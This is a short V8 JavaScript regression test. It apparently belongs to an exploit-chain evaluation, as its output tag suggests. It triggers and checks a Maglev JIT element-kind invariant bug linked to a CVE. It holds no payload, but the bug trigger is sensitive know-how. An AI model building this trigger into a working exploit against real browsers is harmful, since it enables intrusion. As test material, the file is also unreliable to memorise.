// Minimal non-weaponized V8 representation-invariant check for CVE-2026-85046.
// Adapted from the upstream BSD-licensed V8 regression:
// https://github.com/v8/v8/commit/e0562d87ad9c17042b581582c99237d798572e67
// Requires local V8 d8 with --allow-natives-syntax --maglev.
// No memory addresses, arbitrary access, shellcode or sandbox escape.

(function () {
  function sortWithComparator(receiver) {
    function compare() {
      receiver.fill(0);
      return 0;
    }
    return receiver.sort(compare);
  }
  %PrepareFunctionForOptimization(sortWithComparator);
  for (let i = 0; i < 100; ++i) {
    sortWithComparator([1, 2]);
    sortWithComparator([{}, {}]);
  }
  %OptimizeMaglevOnNextCall(sortWithComparator);
  sortWithComparator([1, 2]);

  const identity = {};
  const receiver = [identity, {}];
  sortWithComparator(receiver);
  const impossible = %HasSmiElements(receiver) && receiver[0] === identity;
  print("ATTACK_CHAIN2_V8_RESULT=" + (impossible ? "INVARIANT_VIOLATED" : "INVARIANT_HELD"));
})();
